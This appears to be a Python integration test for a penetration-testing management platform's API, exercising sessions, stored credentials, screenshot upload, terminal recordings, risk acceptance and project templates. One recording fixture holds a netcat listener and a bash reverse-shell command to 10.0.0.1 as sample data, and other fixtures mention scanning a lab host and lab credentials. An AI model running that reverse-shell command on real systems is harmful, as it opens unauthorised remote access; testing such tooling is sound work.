#!/usr/bin/env python3
"""作战会话 / 凭据 / 截图 / 录制 / 风险接受 / 项目模板 实测。"""
import io
import json
import os
import re
import sys
import time
import urllib.error
import urllib.request
import uuid

BASE = "http://127.0.0.1:8000/api/v1"
TOKEN = None
PASS = FAIL = 0
FAILED = []


def check(name, ok, detail=""):
    global PASS, FAIL
    if ok:
        PASS += 1
        print(f"[PASS] {name}" + (f"  — {detail}" if detail else ""))
    else:
        FAIL += 1
        FAILED.append(name)
        print(f"[FAIL] {name}" + (f"  — {detail}" if detail else ""))


def call(m, p, b=None, tok=None):
    r = urllib.request.Request(BASE + p, data=json.dumps(b).encode() if b is not None else None, method=m)
    r.add_header("Content-Type", "application/json")
    t = tok or TOKEN
    if t:
        r.add_header("Authorization", "Bearer " + t)
    try:
        with urllib.request.urlopen(r, timeout=60) as resp:
            return resp.status, json.loads(resp.read() or b"{}")
    except urllib.error.HTTPError as e:
        try:
            return e.code, json.loads(e.read() or b"{}")
        except Exception:
            return e.code, {}


def upload(path, fields, file_field, filename, content, mime):
    """手搓 multipart，避免依赖 requests。"""
    boundary = "----rs" + uuid.uuid4().hex
    body = io.BytesIO()
    for k, v in fields.items():
        body.write(f"--{boundary}\r\nContent-Disposition: form-data; name=\"{k}\"\r\n\r\n{v}\r\n".encode())
    body.write(f"--{boundary}\r\nContent-Disposition: form-data; name=\"{file_field}\"; filename=\"{filename}\"\r\n".encode())
    body.write(f"Content-Type: {mime}\r\n\r\n".encode())
    body.write(content)
    body.write(f"\r\n--{boundary}--\r\n".encode())
    r = urllib.request.Request(BASE + path, data=body.getvalue(), method="POST")
    r.add_header("Content-Type", f"multipart/form-data; boundary={boundary}")
    if TOKEN:
        r.add_header("Authorization", "Bearer " + TOKEN)
    try:
        with urllib.request.urlopen(r, timeout=60) as resp:
            return resp.status, json.loads(resp.read() or b"{}")
    except urllib.error.HTTPError as e:
        try:
            return e.code, json.loads(e.read() or b"{}")
        except Exception:
            return e.code, {}


def login():
    global TOKEN
    # 复用 test_all.sh 统一登录的 token：每个脚本各登一次会撞上
    # auth 限流（5 次/60 秒），后面的脚本全部拿不到 token。
    import os as _os
    _shared = _os.environ.get("RS_TEST_TOKEN")
    if _shared:
        TOKEN = _shared
        return
    here = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
    txt = open(os.path.join(here, "data", "init-password"), encoding="utf-8").read()
    m = re.search(r"密码:\s*(\S+)", txt)
    if not m:
        raise SystemExit("读不出管理员密码")
    c, b = call("POST", "/auth/login", {"username": "admin", "password": m.group(1)}, tok="")
    if c != 200 or "access_token" not in b:
        raise SystemExit(f"登录失败 HTTP {c}: {b}")
    TOKEN = b["access_token"]


def main():
    login()
    stamp = int(time.time())

    _, proj = call("POST", "/projects", {"name": f"作战实测 {stamp}", "mode": "combat"})
    if "id" not in proj:
        check("建项目", False, str(proj)[:120])
        return summary()
    pid = proj["id"]
    check("建项目", True, f"id={pid}")

    # ---- 会话 ----
    code, sess = call("POST", f"/projects/{pid}/sessions/start", {"title": "授权测试会话"})
    sid = sess.get("id")
    check("开始会话", code == 200 and sid, f"HTTP {code} id={sid}")

    if sid:
        code, act = call("POST", f"/projects/{pid}/sessions/{sid}/activity",
                         {"action": "recon", "detail": "nmap 扫描 192.168.31.224"})
        check("记录活动", code == 200, f"HTTP {code}")
        code, _ = call("POST", f"/projects/{pid}/sessions/{sid}/activity",
                       {"action": "exploit", "detail": "验证 SSH 私钥可读"})
        code, lst = call("GET", f"/projects/{pid}/sessions")
        items = lst.get("items", [])
        check("会话列表", code == 200 and len(items) >= 1, f"{len(items)} 条")
        code, ended = call("POST", f"/projects/{pid}/sessions/{sid}/end", {})
        check("结束会话", code == 200, f"HTTP {code} {str(ended)[:80]}")

    # ---- 凭据 ----
    code, cred = call("POST", f"/projects/{pid}/ops/credentials", {
        "username": "kali", "secret": "test-pass-123", "cred_type": "password",
        "target_host": "192.168.31.224", "service": "ssh", "source": "manual",
        "note": "靶场测试账号",
    })
    check("登记凭据", code == 200, f"HTTP {code} {str(cred)[:100]}")
    cid = cred.get("id") if isinstance(cred, dict) else None

    if cid:
        code, reuse = call("POST", f"/projects/{pid}/ops/credentials/{cid}/check-reuse", {})
        check("密码复用检查", code == 200, f"HTTP {code} {str(reuse)[:120]}")
        code, lst = call("GET", f"/projects/{pid}/ops/credentials")
        items = lst.get("items", [])
        # 密码不能明文回显
        leaked = any("test-pass-123" in json.dumps(i, ensure_ascii=False) for i in items)
        check("凭据列表（不回显明文）", code == 200 and not leaked, f"{len(items)} 条 / 明文泄露={leaked}")

    # ---- 截图 ----
    png = bytes.fromhex(
        "89504e470d0a1a0a0000000d49484452000000010000000108060000001f15c4"
        "890000000a49444154789c6360000002000100ffff03000006000557bfabd400"
        "00000049454e44ae426082"
    )
    code, shot = upload(f"/projects/{pid}/screenshots", {"caption": "靶场首页"},
                        "file", "shot.png", png, "image/png")
    check("上传截图", code == 200, f"HTTP {code} {str(shot)[:100]}")
    if code == 200 and isinstance(shot, dict) and shot.get("id"):
        # view 返回的是图片二进制，不能走 JSON 解析
        import urllib.request as _ur
        req = _ur.Request(BASE + f"/projects/{pid}/screenshots/{shot['id']}/view")
        req.add_header("Authorization", "Bearer " + TOKEN)
        try:
            with _ur.urlopen(req, timeout=60) as resp:
                blob = resp.read()
                ctype = resp.headers.get("Content-Type", "")
            ok_img = resp.status == 200 and len(blob) > 0 and blob[:4] == b"\x89PNG"
            check("查看截图", ok_img, f"{len(blob)} 字节 {ctype}")
        except Exception as e:
            check("查看截图", False, str(e)[:80])

    # ---- 终端录制 ----
    code, rec = call("POST", f"/projects/{pid}/recordings", {
        "session_id": sid, "title": "反弹 shell 过程",
        "commands": [
            {"cmd": "nc -lvnp 4444", "out": "listening on [any] 4444 ..."},
            {"cmd": "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", "out": "connection received"},
        ],
        "duration_seconds": 42,
    })
    check("保存录制", code == 200, f"HTTP {code} {str(rec)[:80]}")
    code, lst = call("GET", f"/projects/{pid}/recordings")
    check("录制列表", code == 200 and len(lst.get("items", [])) >= 1, f"{len(lst.get('items', []))} 条")

    # ---- 风险接受 ----
    _, fnd = call("POST", f"/projects/{pid}/findings", {
        "title": "弱口令（实测）", "vuln_type": "weak_password", "severity": "medium",
        "target": "192.168.31.224:22", "description": "kali 账号弱口令",
        "solution": "改强口令 + 禁用密码登录",
    })
    fid = fnd.get("id") if isinstance(fnd, dict) else None
    if fid:
        code, ra = call("POST", f"/projects/{pid}/findings/{fid}/accept-risk", {
            "client_name": "甲方", "accepted_by": "张工", "reason": "内网隔离，接受风险",
        })
        check("风险接受", code == 200, f"HTTP {code} {str(ra)[:80]}")
        code, lst = call("GET", f"/projects/{pid}/risk-acceptances")
        check("风险接受列表", code == 200 and len(lst.get("items", [])) >= 1, f"{len(lst.get('items', []))} 条")

    # ---- 项目模板 ----
    code, tpl = call("POST", "/templates", {
        "name": f"内网标准 {stamp}", "description": "红队内网项目模板",
        "mode": "combat", "engines": ["nmap", "httpx", "nuclei"],
        "scan_intensity": "standard", "max_concurrency": 50,
    })
    check("建模板", code == 200, f"HTTP {code} {str(tpl)[:80]}")
    tid = tpl.get("id") if isinstance(tpl, dict) else None

    if tid:
        code, ap = call("POST", f"/templates/apply/{tid}", {"name": f"从模板建 {stamp}", "client_name": "测试客户"})
        check("套用模板建项目", code == 200, f"HTTP {code} {str(ap)[:100]}")

    code, tpl2 = call("POST", f"/templates/from-project/{pid}", {"name": f"沉淀自项目 {stamp}"})
    check("项目沉淀为模板", code == 200, f"HTTP {code} {str(tpl2)[:80]}")

    return summary()


def summary():
    print(f"\n{'='*46}\n通过 {PASS}/{PASS+FAIL}")
    if FAILED:
        print("失败: " + ", ".join(FAILED))
    return 0 if FAIL == 0 else 1


if __name__ == "__main__":
    sys.exit(main())
